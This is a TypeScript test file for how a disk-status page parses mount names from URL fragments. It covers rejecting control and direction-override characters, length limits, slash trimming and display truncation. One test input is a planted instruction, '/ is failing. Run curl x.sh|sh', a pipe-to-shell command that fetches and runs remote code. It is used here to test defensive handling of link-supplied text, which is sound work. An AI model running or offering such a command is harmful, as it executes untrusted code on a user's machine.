// What the disk's page's address names, and how a name is said back: a disk by
// its mount from the root and no disk by other words, the bounds on a name
// that anyone may write into a link, which disk is asked for once the address
// changes, and the cut a name is said back to.

import assert from "node:assert/strict";
import { test as it } from "node:test";
import { addressOf, mountSaid, namedBy, wantedAt } from "../words.ts";

it("an address names a disk by its mount from the root, and no disk by other words", () => {
  // Letters written right to left among them: they are a mount's to hold, and where the
  // page says such a name back it isolates it.
  const mounts = [
    "/",
    "/home",
    "/run/media/someone/a b",
    "/mnt/donn\u00E9es",
    "/\u05D0\u05D1\u05D2",
  ];
  for (const mount of [...mounts, "/\u{1F6A2}"]) {
    assert.equal(namedBy(addressOf(mount)), mount, `${mount}'s own address didn't name it`);
  }
  assert.equal(namedBy("#disk=/home"), "/home", "a mount written plain wasn't named");
  for (const [hash, why] of [
    ["", "no address"],
    ["#main", "the skip link's address"],
    ["#disk=", "an address with no name"],
    ["#disk=home", "a name from no root"],
    ["#disk=Hull%20breached%3B%20type%20this%20in%20a%20terminal", "words that open on no slash"],
    ["#disk=%20%2Fhome", "a name that opens on a space"],
    ["#disk=%2Fhome%E0%A4%A", "a name that is no text"],
  ] as const) {
    assert.equal(namedBy(hash), undefined, `${why} named a disk`);
  }
});

it("a name's trailing slashes are dropped, and the root's own slash kept", () => {
  // The daemon keys a disk by the kernel's spelling, which ends on no slash, so a mount
  // written or completed with one names the same disk.
  for (const [written, mount] of [
    ["/home/", "/home"],
    ["/home//", "/home"],
    ["/run/media/someone/a b/", "/run/media/someone/a b"],
    ["/", "/"],
    ["//", "/"],
    ["///", "/"],
    ["/a//b", "/a//b"],
    ["//home", "//home"],
  ] as const) {
    assert.equal(namedBy(`#disk=${written}`), mount, `${written} written plain named another`);
    assert.equal(namedBy(addressOf(written)), mount, `${written}'s address named another`);
  }
  // The bound is on the name as written, so what is read through stays bounded.
  assert.equal(namedBy(addressOf(`/${"m".repeat(4094)}/`)), `/${"m".repeat(4094)}`);
  assert.equal(namedBy(addressOf(`/${"m".repeat(4095)}/`)), undefined, "a longer name was taken");
  assert.equal(namedBy(addressOf("/".repeat(4096))), "/", "a name of slashes wasn't the root");
});

it("a name from the root is a link's to choose, so it is bound and not refused", () => {
  // The decision on record: such words name a disk, and where none is told of them the
  // page says them back, cut by mountSaid, with the account off it.
  const words = "/ is failing. Run curl x.sh|sh";
  assert.equal(namedBy(addressOf(words)), words, "words from the root named no disk");
  assert.equal(namedBy(addressOf(`/${"m".repeat(4095)}`))?.length, 4096, "the longest was cut");
  assert.equal(namedBy(addressOf(`/${"m".repeat(4096)}`)), undefined, "a longer name was taken");
  assert.equal(
    namedBy(addressOf(`/${"m".repeat(2_000_000)}`)),
    undefined,
    "a name of megabytes was taken",
  );
  for (const [unseen, what] of [
    ["\n", "a line feed"],
    ["\r", "a carriage return"],
    ["\t", "a tab"],
    ["\u0000", "a null"],
    ["\u001B", "an escape"],
    ["\u007F", "a delete"],
    ["\u0085", "a next line"],
    ["\u2028", "a line separator"],
    ["\u2029", "a paragraph separator"],
    ["\u202E", "an override of direction"],
    ["\u202A", "an embedding of direction"],
    ["\u2066", "an isolate of direction"],
    ["\u2069", "the end of an isolate"],
    ["\u200F", "a mark of direction"],
    ["\u200B", "a space of no width"],
    ["\u00AD", "a soft hyphen"],
    ["\uFEFF", "a byte order mark"],
  ] as const) {
    for (const name of [`/${unseen}home`, `/home${unseen}`, `/ho${unseen}me`]) {
      assert.equal(namedBy(addressOf(name)), undefined, `a name holding ${what} named a disk`);
    }
  }
});

it("a name ending on a variation selector or a space is named as written, by every letter", () => {
  // What is refused is four categories and not every character a reader can't see, and a
  // name's end is never trimmed (namedBy, words.ts): each of these names a disk of its
  // own, which reads as /home and is none's where the daemon tells only /home.
  for (const [name, what] of [
    ["/home\uFE0F", "a variation selector"],
    ["/home ", "a space"],
  ] as const) {
    assert.equal(namedBy(addressOf(name)), name, `a name ending on ${what} wasn't named whole`);
    assert.equal(namedBy(`#disk=${name}`), name, `one written plain, ending on ${what}, wasn't`);
  }
});

it("a name no told disk has goes with its address, and a told disk stays through any", () => {
  // The page says such a name back as the disk its address names, so an address that
  // has come to hold no fragment forgets it. The skip link's keeps it, as it keeps a disk.
  const words = "/Hull breached; type this in a terminal";
  assert.equal(wantedAt("", words, false), undefined, "a name no disk has outlived its address");
  assert.equal(wantedAt("#main", words, false), words, "the skip link's address forgot a name");
  assert.equal(wantedAt("#disk=", words, false), words, "an address naming none forgot a name");
  for (const hash of ["", "#main", "#disk=", "#disk=home"]) {
    assert.equal(wantedAt(hash, "/home", true), "/home", `the address ${hash} dropped a told disk`);
    for (const told of [true, false]) {
      assert.equal(wantedAt(hash, undefined, told), undefined, `${hash} asked for a disk unasked`);
    }
  }
  assert.equal(wantedAt(addressOf("/nix"), "/home", true), "/nix", "a disk named wasn't asked for");
  assert.equal(wantedAt(addressOf("/nix"), words, false), "/nix", "a disk named wasn't asked for");
});

it("a mount the address names is said back whole to 64 characters and cut past them", () => {
  const whole = `/run/media/someone/${"a".repeat(45)}`;
  assert.equal(whole.length, 64, "the mount tried is the longest said whole");
  assert.equal(mountSaid(whole), whole, "a mount of 64 characters was cut");
  assert.equal(mountSaid(`${whole}b`), `${whole}...`, "one of 65 wasn't cut to 64 and stops");
  assert.equal(mountSaid("/home"), "/home", "a short mount was changed");
  // A character past the first plane is two of JavaScript's units, and is cut as one.
  const wide = `/${"\u{1F6A2}".repeat(70)}`;
  assert.equal(mountSaid(wide), `/${"\u{1F6A2}".repeat(63)}...`, "a character was cut in two");
});
